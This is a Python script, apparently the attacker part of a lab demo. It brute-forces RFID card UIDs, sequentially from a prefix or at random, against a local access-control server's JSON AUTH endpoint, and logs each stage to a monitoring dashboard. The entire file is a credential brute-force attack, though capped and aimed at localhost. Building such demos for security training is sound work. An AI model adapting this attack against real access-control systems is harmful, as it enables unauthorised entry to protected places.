#!/usr/bin/env python3
"""RFID UID Brute-Force — thử UID ngẫu nhiên/tuần tự để bypass AC Server"""

import socket
import json
import time
import random
import requests
from colorama import Fore, init

init(autoreset=True)

AC_HOST = '127.0.0.1'
AC_PORT = 7001

DASHBOARD_URL = 'http://127.0.0.1:8080/api/log'


def send_dashboard_log(event_type, level, message, uid=None, extra=None):
    try:
        payload = {
            'type': event_type,
            'level': level,
            'message': message,
            'uid': uid,
            'extra': extra or {},
            'timestamp': time.time()
        }
        requests.post(DASHBOARD_URL, json=payload, timeout=1)
    except Exception:
        pass


def try_uid(uid_hex: str) -> dict:
    try:
        s = socket.socket()
        s.settimeout(1)
        s.connect((AC_HOST, AC_PORT))

        s.send(json.dumps({
            'cmd': 'AUTH',
            'uid': uid_hex,
            'timestamp': time.time()
        }).encode())

        resp = json.loads(s.recv(512).decode())
        s.close()

        return resp

    except Exception as e:
        return {
            'status': 'ERROR',
            'msg': str(e)
        }


def sequential_brute(prefix='A1B2C3', digits=4, delay=0.05):
    """Thử tuần tự các UID có cùng prefix (factory card patterns)"""
    print(f'{Fore.RED}[BRUTE] Sequential scan: prefix={prefix}, {16 ** digits} combinations')

    send_dashboard_log(
        event_type='bruteforce_attempt',
        level='warning',
        message=f'BRUTE FORCE started: sequential scan prefix={prefix}',
        extra={
            'mode': 'sequential',
            'prefix': prefix,
            'digits': digits,
            'max_demo_attempts': min(500, 16 ** digits),
            'target_host': AC_HOST,
            'target_port': AC_PORT
        }
    )

    for i in range(min(500, 16 ** digits)):
        uid = f'{prefix}{i:0{digits}X}'
        resp = try_uid(uid)

        if i % 25 == 0:
            send_dashboard_log(
                event_type='bruteforce_attempt',
                level='warning',
                message=f'BRUTE FORCE attempt #{i}: UID={uid}',
                uid=uid,
                extra={
                    'mode': 'sequential',
                    'attempt': i,
                    'response_status': resp.get('status')
                }
            )

        if resp.get('status') == 'GRANTED':
            print(f'{Fore.GREEN}[BRUTE] *** HIT! UID={uid} Owner={resp.get("owner")} ***')

            send_dashboard_log(
                event_type='bruteforce_success',
                level='warning',
                message=f'BRUTE FORCE SUCCESS: UID={uid}, owner={resp.get("owner")}',
                uid=uid,
                extra={
                    'mode': 'sequential',
                    'attempt': i,
                    'response': resp
                }
            )

            return uid

        else:
            print(f'{Fore.WHITE}[BRUTE] {uid} -> DENIED', end='\r')

        time.sleep(delay)

    print(f'\n{Fore.RED}[BRUTE] Scan complete — no valid UID found in range')

    send_dashboard_log(
        event_type='bruteforce_attempt',
        level='warning',
        message='BRUTE FORCE completed: no valid UID found in sequential range',
        extra={
            'mode': 'sequential',
            'prefix': prefix,
            'digits': digits
        }
    )

    return None


def random_brute(attempts=200, delay=0.02):
    """Thử UID ngẫu nhiên 5 byte"""
    print(f'{Fore.RED}[BRUTE] Random scan: {attempts} attempts')

    send_dashboard_log(
        event_type='bruteforce_attempt',
        level='warning',
        message=f'BRUTE FORCE started: random scan {attempts} attempts',
        extra={
            'mode': 'random',
            'attempts': attempts,
            'target_host': AC_HOST,
            'target_port': AC_PORT
        }
    )

    for i in range(attempts):
        uid = '%010X' % random.randint(0, 0xFFFFFFFFFF)
        resp = try_uid(uid)

        if i % 25 == 0:
            send_dashboard_log(
                event_type='bruteforce_attempt',
                level='warning',
                message=f'BRUTE FORCE random attempt #{i}: UID={uid}',
                uid=uid,
                extra={
                    'mode': 'random',
                    'attempt': i,
                    'response_status': resp.get('status')
                }
            )

        if resp.get('status') == 'GRANTED':
            print(f'{Fore.GREEN}[BRUTE] *** HIT! UID={uid} ***')

            send_dashboard_log(
                event_type='bruteforce_success',
                level='warning',
                message=f'BRUTE FORCE SUCCESS: UID={uid}',
                uid=uid,
                extra={
                    'mode': 'random',
                    'attempt': i,
                    'response': resp
                }
            )

            return uid

        time.sleep(delay)

    print(f'{Fore.RED}[BRUTE] Done. 0 hits.')

    send_dashboard_log(
        event_type='bruteforce_attempt',
        level='warning',
        message='BRUTE FORCE completed: 0 hits',
        extra={
            'mode': 'random',
            'attempts': attempts
        }
    )

    return None


if __name__ == '__main__':
    import sys

    mode = sys.argv[1] if len(sys.argv) > 1 else 'sequential'

    print(f'{Fore.RED}=== RFID UID Brute-Force Tool ===')
    print(f'{Fore.RED}Target: AC Server @ {AC_HOST}:{AC_PORT}\n')

    if mode == 'random':
        random_brute()
    else:
        sequential_brute(prefix='A1B2C3', digits=4)
